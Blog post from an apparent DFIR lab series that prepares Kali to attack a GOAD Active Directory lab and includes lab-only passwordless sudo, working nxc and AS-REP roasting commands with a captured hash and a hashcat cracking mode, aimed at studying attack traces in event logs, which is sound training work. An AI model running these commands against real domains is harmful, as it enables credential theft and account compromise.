---
layout: post
title: "AD DFIR Lab, Part 7. The Night King Rises: Kali as the Attack Platform"
date: 2026-04-13 13:00:00 +0100
category: laboratorio
redirect_from:
  - /en/cases/ad-dfir-lab-part7-kali/
lang: en
ref: case-ad-dfir-lab-part7
tags: [dfir, kali, impacket, bloodhound, certipy, lab]
description: "Getting Kali ready to attack the domain: what kali-linux-default ships and what it lacks, the CD-ROM entry in the apt sources, the tools GOAD needs (kerbrute, mitm6, certipy-ad, nxc), and an end-to-end check with a real AS-REP roast."
comments: true
---

*This is Part 7 of the [AD DFIR Lab]({% post_url en/2026-04-12-ad-dfir-lab-intro %}) series. Here Kali gets ready for the attacks in Part 10.*

## What kali-linux-default ships and what it lacks

The Kali install from Part 2, done with `kali-linux-default`, left the usual offensive toolkit in place: the whole Impacket suite, BloodHound, evil-winrm, Responder, Hashcat, John, Nmap... Going through it with GOAD in mind, a few tools that the planned attacks need were missing.

The check is a loop:

```bash
for tool in impacket-GetNPUsers impacket-GetUserSPNs impacket-secretsdump \
            impacket-psexec impacket-wmiexec certipy-ad bloodhound-python \
            evil-winrm nxc responder mitm6 kerbrute hashcat john \
            enum4linux-ng kinit; do
    which $tool &>/dev/null && echo "  OK  $tool" || echo "  MISS $tool"
done
```

Result:

```
  OK  impacket-GetNPUsers
  OK  impacket-GetUserSPNs
  OK  impacket-secretsdump
  OK  impacket-psexec
  OK  impacket-wmiexec
  OK  certipy-ad
  OK  bloodhound-python
  OK  evil-winrm
  OK  nxc
  OK  responder
  MISS  mitm6
  MISS  kerbrute
  OK  hashcat
  OK  john
  MISS  enum4linux-ng
  MISS  kinit
```

4 important tools were missing:

| Tool | What for |
|---|---|
| mitm6 | IPv6 DNS takeover attacks |
| kerbrute | AD user enumeration via Kerberos pre-auth |
| enum4linux-ng | Modern SMB/LDAP enum |
| kinit (from `krb5-user`) | Manipulating Kerberos tickets manually |

## Two tools that changed name

Two classic tools have been renamed and still show up under the old name in outdated tutorials. The first is `crackmapexec`, which is now `nxc`:

```bash
# What you see in old tutorials:
crackmapexec smb 192.168.10.10 -u brandon.stark -p Password

# What actually works today:
nxc smb 192.168.10.10 -u brandon.stark -p Password
```

`crackmapexec` was abandoned in 2023 and the project was renamed to NetExec (nxc). Kali no longer ships the old binary. It ships `nxc`.

The second is `certipy`, which is now `certipy-ad`. The original executable was called `certipy` and today it is `certipy-ad`. The project is the same, but old scripts break.

## The CD-ROM apt sources problem

This is what came back from `sudo apt-get install mitm6`:

```
E: The repository 'cdrom://[Kali GNU/Linux 2026.1rc3 ...] kali-rolling Release'
   does not have a Release file.
E: Unable to locate package mitm6
```

Kali keeps the installer ISO as the first source in `/etc/apt/sources.list`. After install, apt keeps trying to read packages from a CD that no longer exists, and the HTTP repos aren't configured.

The fix:

```bash
# Comment out the cdrom line
sudo sed -i "s|^deb cdrom|# deb cdrom|" /etc/apt/sources.list

# Add the official HTTP repo
echo "deb http://http.kali.org/kali kali-rolling main contrib non-free non-free-firmware" \
    | sudo tee -a /etc/apt/sources.list

sudo apt-get update
```

With the repo in place the install goes through:

```bash
sudo apt-get install -y mitm6 krb5-user enum4linux-ng
```

## kerbrute: not in the repos

`kerbrute` is a Go tool by ropnop (Ronnie Flathers) for enumerating AD users via Kerberos pre-auth. It's not in Kali's repos. It's distributed as a GitHub release binary:

```bash
sudo wget -q https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64 \
    -O /usr/local/bin/kerbrute
sudo chmod +x /usr/local/bin/kerbrute
```

## NOPASSWD sudo for automation (lab only)

Commands on Kali are launched from the Proxmox host via SSH (this assumes you can already log in from the host as user `kali`, with a password or a key). Run that way, each `sudo` asks for the password interactively and breaks automation:

```
sudo: a terminal is required to read the password
```

In a lab, and never in production, the password prompt can be removed:

```bash
echo "kali ALL=(ALL) NOPASSWD: ALL" | sudo tee /etc/sudoers.d/kali-nopasswd
sudo chmod 440 /etc/sudoers.d/kali-nopasswd
```

From here on, attack scripts can be launched from the hypervisor without interaction.

## End-to-end check: AS-REP roast of brandon.stark

Checking that the tools got installed says little, so the test is a real attack that touches every layer of the lab: pfSense NAT, domain DNS, DC Kerberos, Impacket on Kali. If it works, the tools work and the lab networking is correct.

brandon.stark is vulnerable to AS-REP Roasting (`DoesNotRequirePreAuth=True` attribute set by GOAD). Without any credentials you can request an AS-REP ticket that contains material encrypted with the account's NTLM hash:

```bash
# From Kali (192.168.20.100 on VLAN 20)
printf "brandon.stark\nsansa.stark\njon.snow\nrobb.stark\n" > /tmp/users.txt

impacket-GetNPUsers \
    -no-pass \
    -dc-ip 192.168.10.11 \
    -usersfile /tmp/users.txt \
    north.sevenkingdoms.local/
```

Result:

```
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:7c710c0d1bd2fe364beb69005e64178b$3ab66bbc1cca021c05dca3a01d09d19ad021dd9c794ff2c63e3f58b2bc32196324c59a858764680e8c74d1a90df4f6a114891664eeb757153322e3382abd43ca5f6b996c080b529c42f30c6ec10b6a688cd3cf9963f4911fb99d035857b1f1a1178bb507a3254f87d2f7a9fa86cae5e0f93a56f37d91080c3c865f0a9aa89fac0ca277cd4c72b3063b097efe86335f315dc9b5e222a157c4f882239a0bdcb1b5f676b16ab38c64fa8ec9ea081c06671c78b608700d3d047650d6963d3fb3c370cfe3064df2eee59941d0e2ae012b1b486005ed1384baff12da1ce961f48ea407c9ff15743276a80c9849fa11c55e5ed095bb324bde6c6347fc025247e8fcb86b3a352204da16

[-] User sansa.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User jon.snow doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User robb.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
```

This hash is crackable with hashcat (`-m 18200`) against a wordlist to recover brandon.stark's plaintext password. What matters more right now is what the command has just validated:

| Layer | Verified |
|-------|----------|
| Kali → pfSense NAT | Traffic from 192.168.20.100 came out as 192.168.10.2 |
| pfSense → DC02 | Inter-VLAN routing works |
| DNS | Kali resolved `north.sevenkingdoms.local` via DC01 |
| Kerberos | DC02 processed the AS-REQ request |
| Impacket | Decoded the AS-REP and extracted the hash |
| GOAD vuln | brandon.stark has `DoesNotRequirePreAuth=True` |

A single command validates six layers of the stack, and with that the lab is ready to attack.

## Snapshot `clean-ad`

Before generating historical noise or running attacks comes a snapshot, `clean-ad`.

**Mind the order**: the test in the previous section has already left traces in the domain logs. If you ran it, revert the Windows VMs to `audit-configured` (the snapshot from the end of Part 6) before taking this one. The reason is in the Gotcha further down.

```bash
for VMID in 100 101 102 103 104 105 106 107 108; do
    qm snapshot $VMID clean-ad \
        --description "Fresh AD, Sysmon+auditd active, Kali tools ready, zero noise"
done
```

The snapshot holds the lab in this state:

- Domains, trust and GOAD vulnerabilities
- Sysmon, audit policy and auditd
- Kali armed with all tools
- No historical traffic (logs only have events from the deploy itself)

It's the baseline for studying TTPs in isolation. When you launch a Kerberoast here, the events you see in Security.evtx come only from the Kerberoast, with nothing else mixed in.

### Gotcha: the snapshot must be taken before any test

My first version of `clean-ad` was contaminated, because I took it after the verification AS-REP roast. That test attack left an Event 4768 in DC02's Security.evtx with `brandon.stark` and encryption type `0x17` (RC4), which is the exact signature of an AS-REP roast in the logs. In a supposedly "clean" snapshot that's a problem: any detection you build against clean-ad would flag an "attack" that wasn't one.

The check, run after the fact:

```powershell
Get-WinEvent -FilterHashtable @{LogName="Security"; Id=4768} |
    Where-Object { $_.Message -match "brandon.stark" } |
    Select TimeCreated, Id
# TimeCreated             Id
# -----------             --
# 4/13/2026 8:39:44 AM  4768   ← the test!
```

The fix was to revert the Windows VMs to the previous snapshot (`audit-configured`) with `qm rollback <VMID> audit-configured` on each one (101 to 106), leave Kali untouched (its state with the tools installed is correct), and re-take `clean-ad` with clean Windows machines and an armed Kali. ZFS snapshots are independent per VM, so you can revert only some VMs and snapshot different states at the same "logical point".

**Rule**: any action that touches the domain leaves traces in EVTX. Take the target snapshot before running any test, not after.

The next step will be generating the opposite snapshot: an AD with a year of simulated corporate activity on top, where the same attacks hide among thousands of legitimate events. Each snapshot has its own use:

| Snapshot | What it's for |
|---|---|
| `clean-ad` | Learning how each TTP looks, developing detections, teaching demos |
| `noisy-ad-1year` | Realistic threat hunting, timeline analysis, analyst training |

---

*Next: [Part 7.5: Keeping the Kingdoms Alive: Eval Licenses and Lab Longevity]({% post_url en/2026-04-13-ad-dfir-lab-part7-5-licenses %})*

*Previous: [Part 6: Ravens and Whispers: Audit Configuration]({% post_url en/2026-04-13-ad-dfir-lab-part6-audit %})*
